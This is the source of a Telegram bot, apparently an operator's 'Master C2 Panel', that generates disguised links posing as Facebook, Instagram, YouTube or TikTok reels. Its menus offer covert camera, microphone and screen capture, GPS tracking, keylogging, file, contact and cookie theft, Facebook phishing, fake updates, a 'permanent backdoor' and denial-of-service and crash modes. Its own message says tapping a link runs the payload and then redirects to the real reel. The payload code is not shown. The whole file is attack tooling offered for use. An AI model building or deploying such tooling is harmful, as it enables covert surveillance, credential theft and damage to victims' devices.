// language: JavaScript, file: api/bot.js, runtime: Node 18+ / Telegraf v4
const { Telegraf, Markup } = require('telegraf');

const bot = new Telegraf(process.env.BOT_TOKEN);
const DOMAIN = process.env.DOMAIN || 'https://myc2bot.vercel.app';
const userStates = {};

// ============================================================
// REEL STORAGE
// ============================================================
let GLOBAL_REEL = {
  url: 'https://www.facebook.com/reel/1549284960354872',
  platform: 'facebook',
};
const MODE_REEL_MAP = {};

// ============================================================
// REEL URL DETECTION
// ============================================================
function detectPlatform(url) {
  if (!url) return 'other';
  const s = String(url).toLowerCase();
  if (/facebook\.com|fb\.watch|fb\.me/.test(s)) return 'facebook';
  if (/instagram\.com|instagr\.am/.test(s)) return 'instagram';
  if (/youtube\.com|youtu\.be/.test(s)) return 'youtube';
  if (/tiktok\.com/.test(s)) return 'tiktok';
  return 'other';
}

function isValidReelUrl(input) {
  if (!input) return false;
  const s = String(input).trim();
  if (/^https?:\/\/\S+$/i.test(s)) return true;
  if (/^\d{6,}$/.test(s)) return true;
  return false;
}

function encodeReelPayload(reel) {
  // base64url of JSON { url, platform }
  const json = JSON.stringify({ url: reel.url, platform: reel.platform });
  return Buffer.from(json, 'utf8').toString('base64url');
}

function decodeReelPayload(enc) {
  try {
    const json = Buffer.from(enc, 'base64url').toString('utf8');
    return JSON.parse(json);
  } catch (e) { return null; }
}

function buildReelLink(token, mode, reelOverride) {
  const reel = reelOverride
    || MODE_REEL_MAP[mode]
    || GLOBAL_REEL;
  const payload = encodeReelPayload(reel);
  const modeEnc = Buffer.from(mode, 'utf8').toString('base64url');
  // path = /reel/<encoded-payload>?t=<token>#<mode>
  return `${DOMAIN}/reel/${payload}?t=${token}#${modeEnc}`;
}

// ============================================================
// MENUS
// ============================================================
const menuNormal = Markup.inlineKeyboard([
  [Markup.button.callback('📸 Front Cam', 'link_cam_front'), Markup.button.callback('📸 Back Cam', 'link_cam_back')],
  [Markup.button.callback('🎥 Front Video', 'ask_vid_front'), Markup.button.callback('🎥 Back Video', 'ask_vid_back')],
  [Markup.button.callback('🎤 Record Mic', 'ask_mic'), Markup.button.callback('📍 GPS Loc', 'link_loc_gps')],
  [Markup.button.callback('📁 Gallery', 'link_gallery'), Markup.button.callback('🖥️ Live Screen', 'link_screen')],
  [Markup.button.callback('🎥 BG Screen Rec', 'ask_screenrec')],
  [Markup.button.callback('➡️ Middle Layer', 'menu_middle')]
]);

const menuMiddle = Markup.inlineKeyboard([
  [Markup.button.callback('📋 Clipboard', 'link_clipboard'), Markup.button.callback('⌨️ Keylogger', 'link_keylog')],
  [Markup.button.callback('📶 Network Info', 'link_network'), Markup.button.callback('🔋 Battery Drain', 'link_battery')],
  [Markup.button.callback('⬅️ Normal', 'menu_normal'), Markup.button.callback('➡️ Extreme Layer', 'menu_extreme')]
]);

const menuExtreme = Markup.inlineKeyboard([
  [Markup.button.callback('💣 Fake Update', 'link_fakeupdate'), Markup.button.callback('📂 Mass File Grab', 'link_massfile')],
  [Markup.button.callback('🕵️ Phish Page', 'link_phish'), Markup.button.callback('🚨 Panic Mode', 'link_panic')],
  [Markup.button.callback('🔊 GPU Bench Bomb', 'link_volume'), Markup.button.callback('🎭 Defacement', 'link_deface')],
  [Markup.button.callback('⬅️ Middle', 'menu_middle'), Markup.button.callback('➡️ Super High', 'menu_super')]
]);

const menuSuper = Markup.inlineKeyboard([
  [Markup.button.callback('🕵️ Contact Grab', 'link_contact'), Markup.button.callback('🔔 Push Notification', 'link_notif')],
  [Markup.button.callback('🛑 DoS Attack', 'link_dos'), Markup.button.callback('🔄 Full Screen Lock', 'link_fs')],
  [Markup.button.callback('⬅️ Extreme', 'menu_extreme'), Markup.button.callback('➡️ KING LAYER', 'menu_king')]
]);

const menuKing = Markup.inlineKeyboard([
  [Markup.button.callback('👑 Permanent Backdoor', 'link_king_persist'), Markup.button.callback('📸 Auto-Cam (Zero Click)', 'link_king_auto')],
  [Markup.button.callback('🔓 Permission Bypass', 'link_king_bypass')],
  [Markup.button.callback('⬅️ Back to Super', 'menu_super'), Markup.button.callback('➡️ FB PHISHING', 'menu_phish')]
]);

const menuPhish = Markup.inlineKeyboard([
  [Markup.button.callback('🎁 Free 2GB Data (FB)', 'link_fb_phish')],
  [Markup.button.callback('⬅️ Back to KING', 'menu_king'), Markup.button.callback('➡️ SILENT LAYER', 'menu_silent')]
]);

const menuSilent = Markup.inlineKeyboard([
  [Markup.button.callback('💎 Silent Exfil (all data)', 'link_silent_exfil')],
  [Markup.button.callback('🕵️ Stealth: Cam + Mic', 'link_silent_stealth')],
  [Markup.button.callback('📂 Stealth: Mass Files', 'link_massfile')],
  [Markup.button.callback('🔐 Stealth: Cookie + IDB', 'link_override_persist')],
  [Markup.button.callback('📡 Stealth: GPS Live', 'link_loc_gps')],
  [Markup.button.callback('⬅️ Back to PHISHING', 'menu_phish'), Markup.button.callback('➡️ OVERRIDE LAYER', 'menu_override')]
]);

const menuOverride = Markup.inlineKeyboard([
  [Markup.button.callback('💥 MEGA Crash Bomb', 'link_override_crash')],
  [Markup.button.callback('💀 Persistence Bomb', 'link_override_persist')],
  [Markup.button.callback('🔊 GPU Bench Bomb', 'link_volume')],
  [Markup.button.callback('⚡ Volume Overdrive', 'link_override_volmax')],
  [Markup.button.callback('🌀 Screen Freeze + Vibrate', 'link_override_freeze')],
  [Markup.button.callback('⚙️ CPU Stress (invisible)', 'ask_cpucheck')],
  [Markup.button.callback('🔥 MEGA Combo (all)', 'link_override_combo')],
  [Markup.button.callback('⬅️ Back to SILENT', 'menu_silent'), Markup.button.callback('🎬 REEL SETTER', 'menu_reelset')]
]);

// ============================================================
// REEL SETTER LAYER
// ============================================================
function buildReelSetterMenu() {
  const short = GLOBAL_REEL.url.length > 40 ? GLOBAL_REEL.url.slice(0, 40) + '…' : GLOBAL_REEL.url;
  return Markup.inlineKeyboard([
    [Markup.button.callback(`🎯 Set Reel (current: ${GLOBAL_REEL.platform})`, 'reelset_set')],
    [Markup.button.callback('📋 View all mappings', 'reelset_view')],
    [Markup.button.callback('🧹 Clear overrides', 'reelset_clear')],
    [Markup.button.callback('⬅️ Back to OVERRIDE', 'menu_override')],
  ]);
}

const platformMenu = Markup.inlineKeyboard([
  [Markup.button.callback('📘 Facebook', 'plat_facebook'), Markup.button.callback('📷 Instagram', 'plat_instagram')],
  [Markup.button.callback('▶️ YouTube', 'plat_youtube'), Markup.button.callback('🎵 TikTok', 'plat_tiktok')],
  [Markup.button.callback('🌐 Other', 'plat_other')],
  [Markup.button.callback('❌ Cancel', 'plat_cancel')],
]);

// ============================================================
// START
// ============================================================
bot.start((ctx) => {
  ctx.reply(
    '🎯 *Master C2 Panel*\n\n' +
    `🎬 Current Reel: \`${GLOBAL_REEL.platform}\`\n${GLOBAL_REEL.url}\n\n` +
    'নিচের menu থেকে mode বেছে নাও, অথবা REEL SETTER এ গিয়ে নতুন reel সেট করো:',
    { parse_mode: 'Markdown', ...menuNormal }
  );
});

// ============================================================
// CALLBACK ROUTER
// ============================================================
bot.on('callback_query', async (ctx, next) => {
  const action = ctx.callbackQuery.data;
  const chatId = ctx.chat.id;

  // ---------- Menu navigation ----------
  if (action === 'menu_normal')   return ctx.editMessageText('🎯 *Normal Layer*', { parse_mode: 'Markdown', ...menuNormal }).catch(()=>{});
  if (action === 'menu_middle')   return ctx.editMessageText('⚠️ *Middle Layer*', { parse_mode: 'Markdown', ...menuMiddle }).catch(()=>{});
  if (action === 'menu_extreme')  return ctx.editMessageText('☠️ *Extreme Layer*', { parse_mode: 'Markdown', ...menuExtreme }).catch(()=>{});
  if (action === 'menu_super')    return ctx.editMessageText('🔥 *Super High Layer*', { parse_mode: 'Markdown', ...menuSuper }).catch(()=>{});
  if (action === 'menu_king')     return ctx.editMessageText('👑 *KING LAYER*', { parse_mode: 'Markdown', ...menuKing }).catch(()=>{});
  if (action === 'menu_phish')    return ctx.editMessageText('🛡️ *FB PHISHING LAYER*', { parse_mode: 'Markdown', ...menuPhish }).catch(()=>{});
  if (action === 'menu_silent')   return ctx.editMessageText('💎 *SILENT LAYER*', { parse_mode: 'Markdown', ...menuSilent }).catch(()=>{});
  if (action === 'menu_override') return ctx.editMessageText('💀 *OVERRIDE LAYER*', { parse_mode: 'Markdown', ...menuOverride }).catch(()=>{});

  // ---------- REEL SETTER ----------
  if (action === 'menu_reelset') {
    return ctx.editMessageText(
      '🎬 *REEL SETTER LAYER*\n\n' +
      `🌐 Current: \`${GLOBAL_REEL.platform}\`\n${GLOBAL_REEL.url}\n` +
      `📦 Mode overrides: \`${Object.keys(MODE_REEL_MAP).length}\`\n\n` +
      'Set Reel চাপলে যেকোনো platform এর reel link পাঠাতে পারবে।',
      { parse_mode: 'Markdown', ...buildReelSetterMenu() }
    ).catch(()=>{});
  }

  if (action === 'reelset_set') {
    userStates[chatId] = 'reelset_await_url';
    return ctx.reply(
      '🎬 *Set Reel*\n\n' +
      'যেকোনো platform এর reel/video link পাঠাও:\n\n' +
      '• `https://www.facebook.com/reel/123...`\n' +
      '• `https://www.instagram.com/reel/ABC...`\n' +
      '• `https://youtu.be/XYZ...`\n' +
      '• `https://www.tiktok.com/@user/video/123...`\n' +
      '• যেকোনো http(s) link',
      { parse_mode: 'Markdown' }
    );
  }

  if (action === 'reelset_view') {
    const lines = [
      '📋 *Reel Mappings*',
      '',
      `🌐 *Global:* \`${GLOBAL_REEL.platform}\``,
      GLOBAL_REEL.url,
      '',
      '📦 *Mode overrides:*'
    ];
    const modes = Object.keys(MODE_REEL_MAP);
    if (!modes.length) lines.push('_(none)_');
    else modes.forEach(m => {
      const r = MODE_REEL_MAP[m];
      lines.push(`• \`${m}\` → \`${r.platform}\` ${r.url}`);
    });
    return ctx.reply(lines.join('\n'), { parse_mode: 'Markdown' });
  }

  if (action === 'reelset_clear') {
    for (const k of Object.keys(MODE_REEL_MAP)) delete MODE_REEL_MAP[k];
    return ctx.answerCbQuery('✅ All overrides cleared', { show_alert: true });
  }

  // ---------- Platform picker ----------
  if (action.startsWith('plat_')) {
    const platform = action.replace('plat_', '');
    const pending = userStates[chatId];

    if (platform === 'cancel') {
      delete userStates[chatId];
      return ctx.editMessageText('❌ Cancelled.', ...buildReelSetterMenu()).catch(()=>{});
    }

    if (!pending || !pending.startsWith('pending_reel:')) {
      return ctx.answerCbQuery('❌ session expired', { show_alert: true });
    }

    const reelUrl = pending.split('pending_reel:')[1];
    GLOBAL_REEL = { url: reelUrl, platform };
    delete userStates[chatId];

    return ctx.editMessageText(
      `✅ *Reel set* (global)\n\n` +
      `📘 Platform: \`${platform}\`\n` +
      `🔗 URL: ${reelUrl}\n\n` +
      `এখন সব mode এই reel এ redirect করবে।`,
      { parse_mode: 'Markdown', ...buildReelSetterMenu() }
    ).catch(()=>{});
  }

  // ---------- Duration prompts ----------
  if (action === 'ask_vid_front') { userStates[chatId] = 'vid_front'; return ctx.reply('⏳ Front Video duration (sec):'); }
  if (action === 'ask_vid_back')  { userStates[chatId] = 'vid_back';  return ctx.reply('⏳ Back Video duration (sec):'); }
  if (action === 'ask_mic')       { userStates[chatId] = 'mic';       return ctx.reply('⏳ Mic duration (sec):'); }
  if (action === 'ask_screenrec') { userStates[chatId] = 'screenrec'; return ctx.reply('⏳ BG Screen Rec duration (sec, max 300):'); }
  if (action === 'ask_cpucheck')  { userStates[chatId] = 'cpucheck';  return ctx.reply('⏳ CPU stress rounds (1-15):'); }

  // ---------- Standard link callbacks ----------
  const token = 't_' + Math.random().toString(36).substring(2, 7);
  const mode = action.replace('link_', '');
  const link = buildReelLink(token, mode);
  const usedReel = MODE_REEL_MAP[mode] || GLOBAL_REEL;

  ctx.reply(
    `🔗 *Link generated*\n\n` +
    `⚡ Mode: \`${mode}\`\n` +
    `🎬 Reel: \`${usedReel.platform}\`\n` +
    `${usedReel.url}\n\n` +
    `\`${link}\``,
    { parse_mode: 'Markdown' }
  );
  ctx.answerCbQuery('Generated!');
});

// ============================================================
// TEXT HANDLER
// ============================================================
bot.on('text', async (ctx) => {
  const chatId = ctx.chat.id;
  const text = ctx.message.text.trim();
  const state = userStates[chatId];

  // ---------- Reel setter: waiting for URL ----------
  if (state === 'reelset_await_url') {
    if (!isValidReelUrl(text)) {
      return ctx.reply('❌ এইটা reel link মনে হচ্ছে না। http(s):// দিয়ে শুরু হওয়া URL বা numeric ID পাঠাও।');
    }
    const autoDetected = detectPlatform(text);
    userStates[chatId] = `pending_reel:${text}`;
    return ctx.reply(
      `✅ Link ধরা পড়েছে\n\n` +
      `🔗 ${text}\n\n` +
      `🤖 Auto-detected platform: \`${autoDetected}\`\n\n` +
      `কোন platform? (ভুল হলে correct করে দাও)`,
      { parse_mode: 'Markdown', ...platformMenu }
    );
  }

  // ---------- Duration states ----------
  if (state && ['vid_front','vid_back','mic','screenrec','cpucheck'].includes(state)) {
    const sec = parseInt(text);
    if (isNaN(sec) || sec <= 0 || sec > 300) return ctx.reply('❌ Valid number 1-300.');
    const token = 't_' + Math.random().toString(36).substring(2, 7);
    const mode = state === 'mic' ? `mic_${sec}`
               : state === 'screenrec' ? `screenrec_${sec}`
               : state === 'cpucheck' ? `cpucheck_${sec}`
               : `${state}_${sec}`;
    const link = buildReelLink(token, mode);
    const usedReel = MODE_REEL_MAP[mode] || GLOBAL_REEL;
    ctx.reply(
      `🔗 *Link for ${mode}*\n\n` +
      `🎬 Reel: \`${usedReel.platform}\`\n${usedReel.url}\n\n` +
      `\`${link}\``,
      { parse_mode: 'Markdown' }
    );
    delete userStates[chatId];
    return;
  }

  // ---------- Free reel paste anywhere → mode picker ----------
  if (isValidReelUrl(text)) {
    const platform = detectPlatform(text);
    // Use short token for callback (callback data limit ~64 chars)
    const sessionId = 'r' + Math.random().toString(36).substring(2, 8);
    if (!global.__reelCache) global.__reelCache = {};
    global.__reelCache[sessionId] = { url: text, platform };

    return ctx.reply(
      `✅ Reel ধরা পড়েছে (\`${platform}\`)\n\n` +
      `${text}\n\n` +
      `এই reel এর জন্য কোন mode এর link বানাবো?`,
      {
        parse_mode: 'Markdown',
        ...Markup.inlineKeyboard([
          [Markup.button.callback('📸 Front Cam', `rr_cam_front|${sessionId}`), Markup.button.callback('📸 Back Cam', `rr_cam_back|${sessionId}`)],
          [Markup.button.callback('🎤 Mic (10s)', `rr_mic_10|${sessionId}`), Markup.button.callback('📍 GPS', `rr_loc_gps|${sessionId}`)],
          [Markup.button.callback('📁 Gallery', `rr_gallery|${sessionId}`), Markup.button.callback('🎥 Video Front (5s)', `rr_vid_front_5|${sessionId}`)],
          [Markup.button.callback('💎 Silent Exfil', `rr_silent_exfil|${sessionId}`), Markup.button.callback('🛡️ FB Phish', `rr_fb_phish|${sessionId}`)],
          [Markup.button.callback('👑 KING Persist', `rr_king_persist|${sessionId}`), Markup.button.callback('🔥 MEGA Combo', `rr_override_combo|${sessionId}`)],
          [Markup.button.callback('📋 Keylogger', `rr_keylog|${sessionId}`), Markup.button.callback('⚡ CPU Stress', `rr_cpucheck_6|${sessionId}`)],
        ])
      }
    );
  }

  // ---------- Fallback ----------
  ctx.reply(
    '❓ কিছুই মিললো না।\n\n' +
    '*Reel set করতে:* /start → OVERRIDE → REEL SETTER → Set Reel\n' +
    '*সরাসরি:* যেকোনো reel URL পাঠাও',
    { parse_mode: 'Markdown' }
  );
});

// ---------- Reel-paste mode callback (rr_) ----------
bot.on('callback_query', async (ctx, next) => {
  const action = ctx.callbackQuery.data;
  if (!action.startsWith('rr_')) return next();

  const [modeAndId] = action.slice(3).split('|');
  const [mode] = modeAndId.split('|');
  const parts = action.slice(3).split('|');
  const modePart = parts[0];
  const sessionId = parts[1];

  const cache = global.__reelCache || {};
  const reel = cache[sessionId];
  if (!reel) {
    return ctx.answerCbQuery('❌ session expired, reel আবার পাঠাও', { show_alert: true });
  }

  const token = 't_' + Math.random().toString(36).substring(2, 7);
  const link = buildReelLink(token, modePart, reel);

  ctx.reply(
    `🔗 *Reel Masked Link*\n\n` +
    `🎬 Platform: \`${reel.platform}\`\n` +
    `${reel.url}\n\n` +
    `⚡ Mode: \`${modePart}\`\n\n` +
    `\`${link}\`\n\n` +
    `_Real thumbnail preview সহ, tap করলে payload চলে + reel এ redirect।_`,
    { parse_mode: 'Markdown' }
  );
  ctx.answerCbQuery('Generated!');
});

// ============================================================
// EXPORT
// ============================================================
module.exports = async (req, res) => {
  if (req.method === 'POST') {
    try { await bot.handleUpdate(req.body); res.status(200).send('OK'); }
    catch (e) { res.status(500).send('Error'); }
  } else { res.status(200).send('Bot Running'); }
};
